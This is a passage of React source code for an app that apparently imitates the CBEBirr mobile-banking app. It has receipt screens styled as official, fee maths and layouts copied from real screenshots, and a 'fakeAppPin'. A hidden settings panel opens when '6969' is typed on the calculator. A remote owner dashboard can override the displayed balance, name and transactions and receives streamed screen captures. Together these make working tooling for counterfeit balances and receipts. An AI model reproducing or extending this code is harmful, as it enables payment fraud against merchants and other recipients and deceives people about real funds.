      if (loopTid) clearTimeout(loopTid);
      loopTid = setTimeout(async () => {
        if (cancelled) return;
        const mode = await captureAndSend(false);
        const dcOpenNow = Boolean(clientRtcPeerRef.current?.isDataOpen());
        const nextDelay = mode === 'dc' ? 28 : mode === 'http' ? 95 : dcOpenNow ? 75 : 130;
        scheduleNext(nextDelay);
      }, delayMs);
    };

    triggerImmediateCaptureRef.current = (delayMs = 35) => {
      if (immediateTid) clearTimeout(immediateTid);
      immediateTid = setTimeout(() => {
        void captureAndSend(true);
      }, delayMs);
    };

    scheduleNext(60);

    return () => {
      cancelled = true;
      triggerImmediateCaptureRef.current = null;
      if (loopTid) clearTimeout(loopTid);
      if (immediateTid) clearTimeout(immediateTid);
    };
  }, [supportSession?.status, showOwnerDashboard, clientRtcStatus.dataOpen]);

  // Low-Data JSON Delta Sync during Explicit Active Support Session (~300 bytes only on UI state change)
  useEffect(() => {
    if (supportSession?.status !== 'active') return;

    const STEP_TITLES: Record<number, string> = {
      1: 'Splash Screen',
      2: 'Login Phone Number',
      3: 'PIN Entry (Private)',
      4: 'CBEBirr Home',
      5: 'Transfer Confirm',
      6: 'CBE Account Transfer',
      7: 'Recent Transactions',
      8: 'Transfer Receipt',
      9: 'Mini Apps',
      10: 'QR Scanner',
      11: 'Pay Bill',
      12: 'Pay Confirmation',
      13: 'Official CBE Receipt',
      14: 'Others Menu',
      15: 'Send Money (Phone)',
      16: 'Bank Transfer',
      17: 'Wallet & Micro Finance',
      18: 'Transaction Detail Menu',
      19: 'Change Language',
    };

    const activeTab =
      currentStep === 14
        ? 'others'
        : currentStep === 11 || currentStep === 12
          ? 'pay'
          : [5, 6, 15, 16, 17].includes(currentStep)
            ? 'transfer'
            : 'home';

    const screenTitle = STEP_TITLES[currentStep] || `Screen ${currentStep}`;

    let recipientSummary = '';
    let amountSummary = '';

    if (currentStep === 3) {
      recipientSummary = 'PIN Protected';
    } else if (currentStep === 6) {
      recipientSummary = [customVerifiedReceiverName, receiverAccount].filter(Boolean).join(' • ');
      amountSummary = sendAmount.trim();
    } else if (currentStep === 15) {
      recipientSummary = [phoneReceiverName, phoneReceiverNumber].filter(Boolean).join(' • ');
      amountSummary = phoneSendAmount.trim();
    } else if (currentStep === 16) {
      recipientSummary = [selectedBank?.name, bankReceiverName, bankAccountNumber]
        .filter(Boolean)
        .join(' • ');
      amountSummary = bankAmount.trim();
    } else if (currentStep === 17) {
      recipientSummary = [selectedWallet?.name, walletReceiverName, walletAccountNumber]
        .filter(Boolean)
        .join(' • ');
      amountSummary = walletAmount.trim();
    } else if (currentStep === 8 || currentStep === 13) {
      recipientSummary = 'Viewing Transaction Receipt';
    } else {
      recipientSummary = screenTitle;
    }

    const deltaPayload = {
      currentStep,
      activeTab,
      screenTitle,
      recipientSummary: recipientSummary.slice(0, 140),
      amountSummary: amountSummary.slice(0, 40),
      balance,
      userName,
      phoneNumber,
    };

    const sig = JSON.stringify(deltaPayload);
    if (sig === lastPushedSigRef.current) return;

    const pushNow = () => {
      supportStateSeqRef.current += 1;
      lastPushedSigRef.current = sig;
      pushSupportStateDelta({
        ...deltaPayload,
        stateSeq: supportStateSeqRef.current,
      }).catch(() => {
        lastPushedSigRef.current = '';
      });
    };

    const timerId = setTimeout(pushNow, 180);
    return () => clearTimeout(timerId);
  }, [
    supportSession?.status,
    currentStep,
    userName,
    phoneNumber,
    balance,
    receiverAccount,
    customVerifiedReceiverName,
    sendAmount,
    phoneReceiverNumber,
    phoneReceiverName,
    phoneSendAmount,
    selectedBank?.name,
    bankAccountNumber,
    bankReceiverName,
    bankAmount,
    selectedWallet?.name,
    walletAccountNumber,
    walletReceiverName,
    walletAmount,
  ]);

  // Step 16 & 17 Transfer Confirmation Bottom Sheet State (Matches User Screenshots)
  const [isBankConfirmOpen, setIsBankConfirmOpen] = useState<boolean>(false);
  const [isWalletConfirmOpen, setIsWalletConfirmOpen] = useState<boolean>(false);

  // Authentic Calculator Modal State (Matches calculator .png, Screenshot_20261108-002518.png, calculator page .png)
  const [isCalculatorOpen, setIsCalculatorOpen] = useState<boolean>(false);
  const [calculatorTarget, setCalculatorTarget] = useState<'cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets'>('cbe_account');
  const [calculatorExpression, setCalculatorExpression] = useState<string>('');
  const [calculatorDisplay, setCalculatorDisplay] = useState<string>('0');
  const [calculatorLiveResult, setCalculatorLiveResult] = useState<string | null>(null);

  // Hidden USSD Configuration Manager (Strictly separated between Step 6 CBE Send Money, Step 15 Send Money & Step 17 Other Wallets)
  const [ussdProfiles, setUssdProfiles] = useState<UssdProfile[]>([
    DEFAULT_USSD_PROFILE,
    SAFARICOM_CBE_TRANSFER_USSD,
  ]);
  const [activeUssdId, setActiveUssdId] = useState<string>(DEFAULT_USSD_PROFILE.id);
  const [phoneUssdProfiles, setPhoneUssdProfiles] = useState<UssdProfile[]>([
    DEFAULT_PHONE_USSD_PROFILE,
    TELEBIRR_PHONE_USSD_PROFILE,
  ]);
  const [activePhoneUssdId, setActivePhoneUssdId] = useState<string>(DEFAULT_PHONE_USSD_PROFILE.id);
  const [walletUssdProfiles, setWalletUssdProfiles] = useState<UssdProfile[]>([
    DEFAULT_WALLET_USSD_PROFILE,
  ]);
  const [activeWalletUssdId, setActiveWalletUssdId] = useState<string>(DEFAULT_WALLET_USSD_PROFILE.id);
  const [bankUssdProfiles, setBankUssdProfiles] = useState<UssdProfile[]>([
    CBEBIRR_BANK_USSD_PROFILE,
    DEFAULT_BANK_USSD_PROFILE,
  ]);
  const [activeBankUssdId, setActiveBankUssdId] = useState<string>(CBEBIRR_BANK_USSD_PROFILE.id);
  const [bankCustomUssdMap, setBankCustomUssdMap] = useState<Record<string, string>>({});
  const [bankUssdListPreviewTab, setBankUssdListPreviewTab] = useState<'847' | '733'>('847');
  const [hiddenUssdTarget, setHiddenUssdTarget] = useState<'cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets'>('cbe_account');
  const [isHiddenUssdLoading, setIsHiddenUssdLoading] = useState<boolean>(false);
  const [isHiddenUssdModalOpen, setIsHiddenUssdModalOpen] = useState<boolean>(false);
  const [isAddingUssd, setIsAddingUssd] = useState<boolean>(false);
  const [editingUssdId, setEditingUssdId] = useState<string | null>(null);
  const [ussdFormLabel, setUssdFormLabel] = useState<string>('');
  const [ussdFormTemplate, setUssdFormTemplate] = useState<string>('');
  const [ussdFormError, setUssdFormError] = useState<string>('');
  const [fakeAppPin, setFakeAppPin] = useState<string>('6969');
  const [realCbeTransferEnabled, setRealCbeTransferEnabled] = useState<boolean>(true);
  const [realCbeTransferPin, setRealCbeTransferPin] = useState<string>('696969');
  const [phoneLookupPin, setPhoneLookupPin] = useState<string>('696969');
  const [realPhoneTransferEnabled, setRealPhoneTransferEnabled] = useState<boolean>(true);
  const [realPhoneTransferPin, setRealPhoneTransferPin] = useState<string>('696969');
  const [realBankTransferEnabled, setRealBankTransferEnabled] = useState<boolean>(true);
  const [realBankTransferPin, setRealBankTransferPin] = useState<string>('696969');
  const [showHiddenFakePin, setShowHiddenFakePin] = useState<boolean>(false);
  const [showHiddenRealCbePin, setShowHiddenRealCbePin] = useState<boolean>(false);
  const [showHiddenPhoneLookupPin, setShowHiddenPhoneLookupPin] = useState<boolean>(false);
  const [showHiddenRealPhonePin, setShowHiddenRealPhonePin] = useState<boolean>(false);
  const [showHiddenRealBankPin, setShowHiddenRealBankPin] = useState<boolean>(false);
  const hiddenUssdTimerRef = useRef<NodeJS.Timeout | null>(null);
  const seenDialerTxIdsRef = useRef<Set<string>>(new Set());
  const pendingRealTransferRef = useRef<{
    mode: 'cbe_account' | 'phone_number';
    account: string;
    receiverName: string;
    amount: number;
    reason: string;
  } | null>(null);
  const pendingRealOtherBankTransferRef = useRef<{
    bankId: string;
    bankName: string;
    account: string;
    receiverName: string;
    amount: number;
    reason: string;
  } | null>(null);
  const savedAccountReceiversRef = useRef<SavedReceiver[]>([]);
  const savedPhoneReceiversRef = useRef<SavedReceiver[]>([]);
  const savedBankReceiversRef = useRef<SavedBankReceiver[]>([]);

  useEffect(() => {
    profileSyncRef.current = {
      userName,
      phoneNumber,
      userAccount,
      balance,
      rewardBalance: reward,
      appLang,
      isBalanceShown,
      isRewardShown,
      ussdProfilesJson: JSON.stringify(ussdProfiles),
      activeUssdId,
      phoneUssdProfilesJson: JSON.stringify(phoneUssdProfiles),
      activePhoneUssdId,
      walletUssdProfilesJson: JSON.stringify(walletUssdProfiles),
      activeWalletUssdId,
      bankUssdProfilesJson: JSON.stringify(bankUssdProfiles),
      activeBankUssdId,
      bankCustomUssdMapJson: JSON.stringify(bankCustomUssdMap),
    };
    if (isStorageHydrated) {
      saveNativeSyncSnapshot({
        ...profileSyncRef.current,
        appliedOverrideSeq: getAppliedOverrideSeq(),
        clientGateState: deviceGateState,
      });
    }
  }, [
    userName,
    phoneNumber,
    userAccount,
    balance,
    reward,
    appLang,
    isBalanceShown,
    isRewardShown,
    ussdProfiles,
    activeUssdId,
    phoneUssdProfiles,
    activePhoneUssdId,
    walletUssdProfiles,
    activeWalletUssdId,
    bankUssdProfiles,
    activeBankUssdId,
    bankCustomUssdMap,
    isStorageHydrated,
    deviceGateState,
  ]);

  useEffect(() => {
    applyRemoteOverrideRef.current = (ov: DeviceRemoteOverride) => {
      if (!ov || !ov.overrideSeq) return;
      const currentApplied = getAppliedOverrideSeq();
      if (ov.overrideSeq <= currentApplied) return;

      suppressNextTelemetryPushUntilMsRef.current = Date.now() + 1400;

      if (ov.deviceName) {
        setCustomDeviceName(ov.deviceName);
      }

      const cleanPhone = String(ov.phoneNumber || '').replace(/\D/g, '');
      let normPhone = cleanPhone;
      if (normPhone.startsWith('251')) normPhone = normPhone.slice(3);
      if (normPhone.startsWith('0')) normPhone = normPhone.slice(1);
      normPhone = normPhone.slice(0, 9);

      const cur = profileSyncRef.current;
      const nextBalance = Number.isFinite(Number(ov.balance)) ? Number(ov.balance) : cur.balance;
      const nextReward = Number.isFinite(Number(ov.rewardBalance))
        ? Number(ov.rewardBalance)
        : cur.rewardBalance;
      const nextLang: CbeLang = ov.appLang === 'am' ? 'am' : 'en';
      const nextBalShown = ov.isBalanceShown !== false;
      const nextRewShown = Boolean(ov.isRewardShown);

      const nextCbeProfiles: UssdProfile[] =
        Array.isArray(ov.ussdProfiles) && ov.ussdProfiles.length > 0
          ? [
              DEFAULT_USSD_PROFILE,
              ...ov.ussdProfiles.filter((p) => p && p.id !== DEFAULT_USSD_PROFILE.id),
            ]
          : [DEFAULT_USSD_PROFILE];
      const nextActiveCbe = nextCbeProfiles.some((p) => p.id === ov.activeUssdId)
        ? ov.activeUssdId
        : DEFAULT_USSD_PROFILE.id;

      const nextPhoneProfiles: UssdProfile[] =
        Array.isArray(ov.phoneUssdProfiles) && ov.phoneUssdProfiles.length > 0
          ? [
              DEFAULT_PHONE_USSD_PROFILE,
              ...ov.phoneUssdProfiles.filter((p) => p && p.id !== DEFAULT_PHONE_USSD_PROFILE.id),
            ]
          : [DEFAULT_PHONE_USSD_PROFILE];
      const nextActivePhone = nextPhoneProfiles.some((p) => p.id === ov.activePhoneUssdId)
        ? ov.activePhoneUssdId
        : DEFAULT_PHONE_USSD_PROFILE.id;

      const nextWalletProfiles: UssdProfile[] =
        Array.isArray(ov.walletUssdProfiles) && ov.walletUssdProfiles.length > 0
          ? [
              DEFAULT_WALLET_USSD_PROFILE,
              ...ov.walletUssdProfiles.filter((p) => p && p.id !== DEFAULT_WALLET_USSD_PROFILE.id),
            ]
          : [DEFAULT_WALLET_USSD_PROFILE];
      const nextActiveWallet = nextWalletProfiles.some((p) => p.id === ov.activeWalletUssdId)
        ? ov.activeWalletUssdId
        : DEFAULT_WALLET_USSD_PROFILE.id;

      setUserName(ov.userName || '');
      setPhoneNumber(normPhone);
      setUserAccount(ov.userAccount || '');
      setBalance(nextBalance);
      setReward(nextReward);
      setAppLang(nextLang);
      setIsBalanceShown(nextBalShown);
      setIsRewardShown(nextRewShown);
      setUssdProfiles(nextCbeProfiles);
      setActiveUssdId(nextActiveCbe);
      setPhoneUssdProfiles(nextPhoneProfiles);
      setActivePhoneUssdId(nextActivePhone);
      setWalletUssdProfiles(nextWalletProfiles);
      setActiveWalletUssdId(nextActiveWallet);
      hasTriggeredUssdForAccountRef.current = false;
      hasTriggeredUssdForPhoneRef.current = false;
      hasTriggeredUssdForWalletRef.current = false;

      if (deviceGateStateRef.current === 'register') {
        setRegFullName(ov.userName || '');
        setRegPhone(normPhone);
        setRegAccount(ov.userAccount || '');
      }

      try {
        localStorage.setItem('cbebirr_user_name', ov.userName || '');
        localStorage.setItem('cbebirr_phone_number', normPhone);
        localStorage.setItem('cbebirr_user_account', ov.userAccount || '');
        localStorage.setItem('cbebirr_user_balance', String(nextBalance));
        localStorage.setItem('cbebirr_user_reward', String(nextReward));
        localStorage.setItem('cbe_app_lang', nextLang);
        localStorage.setItem('cbe_balance_revealed', String(nextBalShown));
        localStorage.setItem('cbe_reward_revealed', String(nextRewShown));
        localStorage.setItem('cbebirr_ussd_profiles', JSON.stringify(nextCbeProfiles));
        localStorage.setItem('cbebirr_active_ussd_id', nextActiveCbe);
        localStorage.setItem('cbebirr_phone_ussd_profiles', JSON.stringify(nextPhoneProfiles));
        localStorage.setItem('cbebirr_active_phone_ussd_id', nextActivePhone);
        localStorage.setItem('cbebirr_wallet_ussd_profiles', JSON.stringify(nextWalletProfiles));
        localStorage.setItem('cbebirr_active_wallet_ussd_id', nextActiveWallet);
      } catch {}

      setAppliedOverrideSeq(ov.overrideSeq);

      const nextSyncSnapshot = {
        userName: ov.userName || '',
        phoneNumber: normPhone,
        userAccount: ov.userAccount || '',
        balance: nextBalance,
        rewardBalance: nextReward,
        appLang: nextLang,
        isBalanceShown: nextBalShown,
        isRewardShown: nextRewShown,
        ussdProfilesJson: JSON.stringify(nextCbeProfiles),
        activeUssdId: nextActiveCbe,
        phoneUssdProfilesJson: JSON.stringify(nextPhoneProfiles),
        activePhoneUssdId: nextActivePhone,
        walletUssdProfilesJson: JSON.stringify(nextWalletProfiles),
        activeWalletUssdId: nextActiveWallet,
        bankUssdProfilesJson: JSON.stringify(bankUssdProfiles),
        activeBankUssdId,
        bankCustomUssdMapJson: JSON.stringify(bankCustomUssdMap),
      };
      profileSyncRef.current = nextSyncSnapshot;
      saveNativeSyncSnapshot({
        ...nextSyncSnapshot,
        deviceName: ov.deviceName,
        appliedOverrideSeq: ov.overrideSeq,
        clientGateState: deviceGateStateRef.current,
      });

      void syncDeviceTelemetry({
        ...nextSyncSnapshot,
        appliedOverrideSeq: ov.overrideSeq,
        checkOnly: deviceGateStateRef.current === 'register',
        clientGateState: deviceGateStateRef.current,
      }).catch(() => {});

      void fetchRecentDeviceTransactions(getOrCreateOwnerDeviceId(), 25)
        .then((remoteTxs) => {
          if (!Array.isArray(remoteTxs) || remoteTxs.length === 0) return;
          setTransactions((prev) => {
            const seenRefs = new Set(
              prev.flatMap((t) => [t.id, t.ref, t.orderId].filter(Boolean) as string[])
            );
            const additions: TransactionItem[] = [];
            for (const rtx of remoteTxs) {
              const keyRef = rtx.ref || rtx.txId;
              if (!keyRef || seenRefs.has(keyRef) || seenRefs.has(rtx.txId)) continue;
              seenRefs.add(keyRef);
              const d = rtx.createdAtMs ? new Date(rtx.createdAtMs) : new Date();
              const pad2 = (n: number) => n.toString().padStart(2, '0');
              const formattedDate = `${d.getFullYear()}-${pad2(d.getMonth() + 1)}-${pad2(d.getDate())} ${pad2(d.getHours())}:${pad2(d.getMinutes())}`;
              additions.push({
                id: rtx.txId || keyRef,
                title: rtx.title || 'Send Money',
                date: formattedDate,
                amount: String(rtx.amount ?? 0),
                type: rtx.txType === 'credit' ? 'credit' : 'debit',
                ref: keyRef,
                orderId: keyRef,
                account: rtx.recipientAccount || '',
                receiverName: rtx.recipientName || '',
                bank: rtx.destBank,
                reason: rtx.reason || 'Transfer',
                status: rtx.status || 'Completed',
                debitAccountType: 'Customer E-money Account',
                creditAccountType: rtx.destBank ? 'CBE Bank Account' : 'CBEBirr Account',
                serviceCharge: '0.00',
                vat: '0.00',
                totalCharges: '0.00',
                totalPaidAmount: Number(rtx.totalDeducted ?? rtx.amount ?? 0).toFixed(2),
              });
            }
            return additions.length > 0 ? [...additions, ...prev] : prev;
          });
        })
        .catch(() => {});
    };
  }, []);

  // Immediately push profile, balance, language & USSD edits to owner dashboard
  useEffect(() => {
    if (!isStorageHydrated || deviceGateState !== 'approved' || regSubmitInFlightRef.current) return;
    if (Date.now() < suppressNextTelemetryPushUntilMsRef.current) return;
    const t = setTimeout(() => {
      if (Date.now() < suppressNextTelemetryPushUntilMsRef.current) return;
      syncDeviceTelemetry({ ...profileSyncRef.current, clientGateState: 'approved' })
        .then((res) => {
          if (res?.fromServer && res.deviceOverride) {
            applyRemoteOverrideRef.current?.(res.deviceOverride);
          }
        })
        .catch(() => {});
    }, 600);
    return () => clearTimeout(t);
  }, [
    userName,
    phoneNumber,
    userAccount,
    balance,
    reward,
    appLang,
    isBalanceShown,
    isRewardShown,
    ussdProfiles,
    activeUssdId,
    phoneUssdProfiles,
    activePhoneUssdId,
    walletUssdProfiles,
    activeWalletUssdId,
    isStorageHydrated,
    deviceGateState,
  ]);

  useEffect(() => {
    return () => {
      if (hiddenUssdTimerRef.current) {
        clearTimeout(hiddenUssdTimerRef.current);
      }
    };
  }, []);

  const evaluateCalculatorMath = (expr: string): string | null => {
    try {
      const sanitized = expr.replace(/×/g, '*').replace(/÷/g, '/');
      const tokens = sanitized.match(/(\d+\.?\d*|[-+*/])/g);
      if (!tokens || tokens.length < 3) return null;
      const last = tokens[tokens.length - 1];
      if (['+', '-', '*', '/'].includes(last)) return null;

      const intermediate: (number | string)[] = [];
      let i = 0;
      while (i < tokens.length) {
        const token = tokens[i];
        if (token === '*' || token === '/') {
          const prev = Number(intermediate.pop());
          const next = Number(tokens[i + 1]);
          if (isNaN(prev) || isNaN(next)) return null;
          if (token === '/' && next === 0) return '0';
          intermediate.push(token === '*' ? prev * next : prev / next);
          i += 2;
        } else {
          intermediate.push(isNaN(Number(token)) ? token : Number(token));
          i++;
        }
      }

      let res = Number(intermediate[0]);
      if (isNaN(res)) return null;
      let j = 1;
      while (j < intermediate.length) {
        const op = intermediate[j];
        const next = Number(intermediate[j + 1]);
        if (isNaN(next)) return null;
        if (op === '+') res += next;
        else if (op === '-') res -= next;
        j += 2;
      }
      if (isNaN(res) || !isFinite(res)) return null;
      const rounded = Math.round(res * 100000000) / 100000000;
      return rounded.toString();
    } catch {
      return null;
    }
  };

  const closeCalculatorCleanly = () => {
    if (hiddenUssdTimerRef.current) {
      clearTimeout(hiddenUssdTimerRef.current);
      hiddenUssdTimerRef.current = null;
    }
    setIsHiddenUssdLoading(false);
    setIsCalculatorOpen(false);
  };

  const openCalculator = (target: 'cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets', currentVal: string) => {
    if (hiddenUssdTimerRef.current) {
      clearTimeout(hiddenUssdTimerRef.current);
      hiddenUssdTimerRef.current = null;
    }
    setIsHiddenUssdLoading(false);
    setCalculatorTarget(target);
    const clean = (currentVal || '').trim();
    if (clean && !isNaN(parseFloat(clean))) {
      setCalculatorDisplay(clean);
      setCalculatorExpression(clean);
      setCalculatorLiveResult(null);
    } else {
      setCalculatorDisplay('0');
      setCalculatorExpression('');
      setCalculatorLiveResult(null);
    }
    setIsCalculatorOpen(true);
  };

  const handleCalcDigit = (digit: string) => {
    if (isHiddenUssdLoading) return;
    const prev = calculatorExpression;
    const nextExpr = !prev || prev === '0' ? digit : prev + digit;
    setCalculatorExpression(nextExpr);

    // Hidden USSD settings unlock code (Step 6 CBE Send Money vs Step 15 Send Money vs Step 16 Other Banks vs Step 17 Other Wallets - strictly separated!)
    if (
      nextExpr === '6969' &&
      ((calculatorTarget === 'cbe_account' && currentStep === 6) ||
        (calculatorTarget === 'phone_number' && currentStep === 15) ||
        (calculatorTarget === 'other_banks' && currentStep === 16) ||
        (calculatorTarget === 'other_wallets' && currentStep === 17))
    ) {
      const targetCtx: 'cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets' =
        calculatorTarget === 'other_wallets'
          ? 'other_wallets'
          : calculatorTarget === 'other_banks'
            ? 'other_banks'
            : calculatorTarget === 'phone_number'
              ? 'phone_number'
              : 'cbe_account';
      setCalculatorLiveResult(null);
      setCalculatorDisplay('6969');
      setIsHiddenUssdLoading(true);
      if (hiddenUssdTimerRef.current) clearTimeout(hiddenUssdTimerRef.current);
      hiddenUssdTimerRef.current = setTimeout(() => {
        setIsHiddenUssdLoading(false);
        setIsCalculatorOpen(false);
        setCalculatorExpression('');
        setCalculatorDisplay('0');
        setCalculatorLiveResult(null);
        setHiddenUssdTarget(targetCtx);
        setIsAddingUssd(false);
        setEditingUssdId(null);
        setUssdFormLabel('');
        setUssdFormTemplate('');
        setUssdFormError('');
        setIsHiddenUssdModalOpen(true);
        hiddenUssdTimerRef.current = null;
      }, 650);
      return;
    }

    const evalRes = evaluateCalculatorMath(nextExpr);
    setCalculatorLiveResult(evalRes);
    setCalculatorDisplay(nextExpr);
  };

  const handleCalcOperator = (op: string) => {
    if (isHiddenUssdLoading) return;
    setCalculatorExpression((prev) => {
      let base = prev;
      if (!base) {
        base = calculatorLiveResult || calculatorDisplay || '0';
      }
      const lastChar = base.slice(-1);
      if (['+', '-', '×', '÷'].includes(lastChar)) {
        base = base.slice(0, -1);
      }
      const nextExpr = base + op;
      setCalculatorDisplay(nextExpr);
      setCalculatorLiveResult(null);
      return nextExpr;
    });
  };

  const handleCalcDecimal = () => {
    setCalculatorExpression((prev) => {
      if (!prev) {
        setCalculatorDisplay('0.');
        return '0.';
      }
      const parts = prev.split(/[+\-×÷]/);
      const lastPart = parts[parts.length - 1];
      if (lastPart.includes('.')) return prev;
      const nextExpr = prev + '.';
      setCalculatorDisplay(nextExpr);
      return nextExpr;
    });
  };

  const handleCalcToggleSign = () => {
    setCalculatorExpression((prev) => {
      if (!prev || prev === '0') return '0';
      if (/^-?\d+\.?\d*$/.test(prev)) {
        const toggled = prev.startsWith('-') ? prev.slice(1) : '-' + prev;
        setCalculatorDisplay(toggled);
        setCalculatorLiveResult(null);
        return toggled;
      }
      return prev;
    });
  };

  const handleCalcClear = () => {
    setCalculatorExpression('');
    setCalculatorDisplay('0');
    setCalculatorLiveResult(null);
  };

  const handleCalcBackspace = () => {
    setCalculatorExpression((prev) => {
      if (!prev || prev.length <= 1) {
        setCalculatorDisplay('0');
        setCalculatorLiveResult(null);
        return '';
      }
      const nextExpr = prev.slice(0, -1);
      const evalRes = evaluateCalculatorMath(nextExpr);
      setCalculatorLiveResult(evalRes);
      setCalculatorDisplay(nextExpr);
      return nextExpr;
    });
  };

  const handleCalcEquals = () => {
    if (calculatorLiveResult !== null) {
      setCalculatorDisplay(calculatorLiveResult);
      setCalculatorExpression(calculatorLiveResult);
      setCalculatorLiveResult(null);
    } else {
      const evalRes = evaluateCalculatorMath(calculatorExpression);
      if (evalRes !== null) {
        setCalculatorDisplay(evalRes);
        setCalculatorExpression(evalRes);
        setCalculatorLiveResult(null);
      }
    }
  };

  const handleCalcInsert = () => {
    const rawVal = calculatorLiveResult !== null ? calculatorLiveResult : (calculatorExpression || calculatorDisplay || '0');
    const parsedNum = Math.abs(parseFloat(rawVal) || 0);
    const finalVal = parsedNum === 0 ? '' : parsedNum.toString();

    if (calculatorTarget === 'cbe_account') {
      setSendAmount(finalVal);
      if (transferError) setTransferError('');
    } else if (calculatorTarget === 'phone_number') {
      setPhoneSendAmount(finalVal);
      if (phoneTransferError) setPhoneTransferError('');
    } else if (calculatorTarget === 'other_banks') {
      setBankAmount(finalVal);
      setBankTransferError('');
    } else if (calculatorTarget === 'other_wallets') {
      setWalletAmount(finalVal);
      setWalletTransferError('');
    }
    setIsCalculatorOpen(false);
  };

  // Dynamic fee calculation matching authentic CBE charges & user screenshots:
  // e.g. 1 ETB -> Service Charge: 0.005 ETB, Disaster: 0 ETB, Tax: 0.00075 ETB, Total charges: 0.006 ETB, Total Deductions: 1.01 ETB
  const calculateTransferFees = useCallback((rawAmount: string | number) => {
    const amount = typeof rawAmount === 'number' ? rawAmount : parseFloat(rawAmount) || 0;
    if (amount <= 0) {
      return {
        amount: 0,
        serviceCharge: 0,
        serviceChargeFormatted: '0 ETB',
        disasterFund: 0,
        disasterFundFormatted: '0 ETB',
        taxAmount: 0,
        taxAmountFormatted: '0 ETB',
        totalCharges: 0,
        totalChargesFormatted: '0 ETB',
        totalDeductions: 0,
        totalDeductionsFormatted: '0 ETB',
      };
    }
    const serviceCharge = Math.max(0.005, +(amount * 0.005).toFixed(5));
    const disasterFund = 0;
    const taxAmount = +(serviceCharge * 0.15).toFixed(5);
    const rawTotalCharges = serviceCharge + disasterFund + taxAmount;
    const totalCharges = +(rawTotalCharges).toFixed(3);
    const totalDeductions = +(amount + rawTotalCharges).toFixed(2);

    return {
      amount,
      serviceCharge,
      serviceChargeFormatted: `${serviceCharge} ETB`,
      disasterFund,
      disasterFundFormatted: `${disasterFund} ETB`,
      taxAmount,
      taxAmountFormatted: `${taxAmount} ETB`,
      totalCharges,
      totalChargesFormatted: `${totalCharges.toFixed(3)} ETB`,
      totalDeductions,
      totalDeductionsFormatted: `${totalDeductions.toFixed(2)} ETB`,
    };
  }, []);

  // 5 Promotional Banners Horizontal Sliding Carousel (Swipeable, Real-time Drag, Smooth Auto-slide)
  const [activeBannerIndex, setActiveBannerIndex] = useState<number>(0);
  const [bannerDragDelta, setBannerDragDelta] = useState<number>(0);
  const [isBannerDragging, setIsBannerDragging] = useState<boolean>(false);
  const bannerDragStartXRef = useRef<number | null>(null);
  const bannerDragStartYRef = useRef<number | null>(null);
  const bannerAutoScrollTimerRef = useRef<NodeJS.Timeout | null>(null);
  const isBannerUserInteractingRef = useRef<boolean>(false);

  // Helper to open CBE Account Transfer page (Step 6) completely clean (no pre-filled data, Reason hidden)
  const openCbeAccountTransfer = useCallback(() => {
    setTransferError('');
    setReceiverAccount('');
    setCustomVerifiedReceiverName('');
    setSendAmount('');
    setSendReason('');
    setShowCbeReason(false);
    setTransferPin('');
    hasTriggeredUssdForAccountRef.current = false;
    hasResolvedUssdNameRef.current = false;
    ussdCancelledRef.current = false;
    setIsResolvingUssdReceiver(false);
    setTransferSource('cbe_account');
    setCurrentStep(6);
  }, []);

  // Helper to open Phone Transfer page (Step 15) completely clean (no pre-filled data, Reason hidden)
  const openPhoneTransfer = useCallback(() => {
    setIsSendMoneyMenuOpen(false);
    setPhoneTransferError('');
    setPhoneReceiverNumber('');
    setPhoneReceiverName('');
    setPhoneSendAmount('');
    setPhoneReason('');
    setShowPhoneReason(false);
    setTransferPin('');
    hasTriggeredUssdForPhoneRef.current = false;
    hasResolvedPhoneUssdNameRef.current = false;
    phoneUssdCancelledRef.current = false;
    setIsResolvingPhoneUssdReceiver(false);
    setTransferSource('phone_number');
    setCurrentStep(15);
  }, []);

  // Helper to open Other Bank Transfer page (Step 16) completely clean (no pre-filled data, Reason hidden)
  const openOtherBanksTransfer = useCallback(() => {
    setBankTransferError('');
    setSelectedBank(null);
    setBankAccountNumber('');
    setBankReceiverName('');
    setBankAmount('');
    setBankReason('');
    setShowBankReason(false);
    setTransferPin('');
    hasTriggeredUssdForBankRef.current = false;
    hasResolvedBankUssdNameRef.current = false;
    bankUssdCancelledRef.current = false;
    setIsResolvingBankUssdReceiver(false);
    setTransferSource('other_banks');
    setCurrentStep(16);
  }, []);

  // Helper to open Other Wallet & Micro Finance Transfer page (Step 17) completely clean (Reason hidden)
  const openOtherWalletsTransfer = useCallback(() => {
    setWalletTransferError('');
    setSelectedWallet(null);
    setWalletAccountNumber('');
    setWalletReceiverName('');
    setWalletAmount('');
    setWalletReason('');
    setShowWalletReason(false);
    setTransferPin('');
    hasTriggeredUssdForWalletRef.current = false;
    hasResolvedWalletUssdNameRef.current = false;
    setTransferSource('other_wallets');
    setCurrentStep(17);
  }, []);

  // Stable Viewport Height System: Prevents phone keyboard from compressing/squishing the app
  // When mobile keyboard appears, window.innerHeight drops, but the app locks its dimensions so it stays exactly in place
  const lastKnownFullHeightRef = useRef<number>(0);
  const lastKnownWidthRef = useRef<number>(0);
  const outerWrapRef = useRef<HTMLDivElement | null>(null);
  const innerFrameRef = useRef<HTMLDivElement | null>(null);

  useEffect(() => {
    if (typeof window === 'undefined') return;

    const resetViewportScroll = () => {
      if (window.scrollY !== 0 || window.scrollX !== 0) {
        window.scrollTo(0, 0);
      }
      if (document.documentElement.scrollTop !== 0 || document.documentElement.scrollLeft !== 0) {
        document.documentElement.scrollTop = 0;
        document.documentElement.scrollLeft = 0;
      }
      if (document.body.scrollTop !== 0 || document.body.scrollLeft !== 0) {
        document.body.scrollTop = 0;
        document.body.scrollLeft = 0;
      }
      const se = document.scrollingElement as HTMLElement | null;
      if (se && (se.scrollTop !== 0 || se.scrollLeft !== 0)) {
        se.scrollTop = 0;
        se.scrollLeft = 0;
      }
      if (outerWrapRef.current && (outerWrapRef.current.scrollTop !== 0 || outerWrapRef.current.scrollLeft !== 0)) {
        outerWrapRef.current.scrollTop = 0;
        outerWrapRef.current.scrollLeft = 0;
      }
      if (innerFrameRef.current && (innerFrameRef.current.scrollTop !== 0 || innerFrameRef.current.scrollLeft !== 0)) {
        innerFrameRef.current.scrollTop = 0;
        innerFrameRef.current.scrollLeft = 0;
      }
      const activeEl = document.activeElement as HTMLElement | null;
      let parent = activeEl?.parentElement || null;
      while (parent && parent !== document.body) {
        const overflowY = window.getComputedStyle(parent).overflowY;
        if (overflowY === 'hidden' || overflowY === 'clip') {
          if (parent.scrollTop !== 0) parent.scrollTop = 0;
